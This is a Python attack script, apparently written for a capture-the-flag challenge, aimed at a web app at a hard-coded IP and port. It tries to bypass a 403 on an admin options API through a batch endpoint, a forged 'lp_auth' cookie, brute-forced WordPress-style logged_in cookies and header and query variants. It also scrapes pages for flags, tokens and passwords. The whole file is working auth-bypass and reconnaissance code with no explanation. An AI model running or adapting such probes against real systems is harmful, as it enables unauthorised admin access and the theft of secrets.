# -*- coding: utf-8 -*-
"""t95: 403 原文取证 + 全页文本取证 + WP 风格登录 cookie"""
import re, hashlib, json
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()

def g(path, params=None, headers=None):
    h = dict(UA)
    if headers: h.update(headers)
    for i in range(3):
        try:
            return S.get(BASE + path, params=params, headers=h, timeout=25, allow_redirects=False)
        except Exception:
            pass
    return None

print("=== 1. 403 原始回包（含全部响应头）===")
for p in ["/lp-json/lp/v2/admin/options", "/lp-json/lp/v2/admin/stats"]:
    r = g(p)
    print("\n--- GET %s" % p)
    for k, v in r.headers.items():
        print("   %s: %s" % (k, v))
    print("   BODY:", r.text)

print("\n=== batch 内 admin 子请求的完整回包 ===")
r = S.post(BASE + "/lp-json/lp/v2/batch",
           json={"requests": [{"path": "/lp-json/lp/v2/admin/options"}]},
           headers=UA, timeout=25)
print(json.dumps(r.json(), ensure_ascii=False, indent=2)[:2000])

print("\n=== 2. 全页文本取证 ===")
KEYS = ["flag", "FLAG", "secret", "SECRET", "token", "isctf", "ISCTF", "{", "}", "admin_pass", "password", "config"]
for p in ["/docs", "/about", "/stats", "/login", "/admin", "/contact", "/archive", "/tools/hash"]:
    r = g(p, headers={"Cookie": "lp_auth=1"})
    if r is None: continue
    t = r.text
    print("\n--- %s len=%d" % (p, len(t)))
    # 去掉 HTML 标签后的纯文本
    plain = re.sub(r"<script.*?</script>|<style.*?</style>", " ", t, flags=re.S)
    plain = re.sub(r"<[^>]+>", "\n", plain)
    plain = re.sub(r"\n{2,}", "\n", plain).strip()
    print("   PLAIN (first 1800):")
    print("   " + plain[:1800].replace("\n", "\n   "))
    for k in KEYS:
        c = t.count(k)
        if c:
            print("   key %-10s x%d" % (k, c))

print("\n=== 3. WP 风格 logged_in cookie ===")
site_keys = ["http://110.42.47.164:32092", "http://110.42.47.164:32092/", "litepress", "LitePress", ""]
cands = []
for sk in site_keys:
    h = hashlib.md5(sk.encode()).hexdigest()
    for base in ("lp_logged_in_", "wordpress_logged_in_", "litepress_logged_in_"):
        cands.append(base + h)
for n in ("lp_logged_in", "litepress_logged_in", "wordpress_logged_in", "lp_user_login"):
    cands.append(n)
vals = ["adm_7f59bf|9999999999|abcdef0123456789abcdef0123456789|" + hashlib.md5(b"x").hexdigest(),
        "adm_7f59bf", "1", "adm_7f59bf|1|1|1"]
hit = 0
for cn in cands:
    for v in vals:
        r = g("/lp-json/lp/v2/admin/options", headers={"Cookie": "%s=%s" % (cn, v)})
        if r is not None and r.status_code != 403:
            print("  *** HIT %s=%s -> %d %s" % (cn, v, r.status_code, r.text[:200]))
            hit += 1
print("  hits:", hit)

print("\n=== 4. Accept / format 变体 ===")
for hdrs in [{"Accept": "application/json"}, {"Accept": "text/html"},
             {"X-Requested-With": "XMLHttpRequest"},
             {"Content-Type": "application/json"}]:
    for q in ["", "?format=json", "?_method=GET", "?method=GET"]:
        r = g("/lp-json/lp/v2/admin/options" + q, headers=hdrs)
        if r is not None and r.status_code != 403:
            print("  *** %s %s -> %d %s" % (hdrs, q, r.status_code, r.text[:200]))
print("  (无 *** 即全 403)")
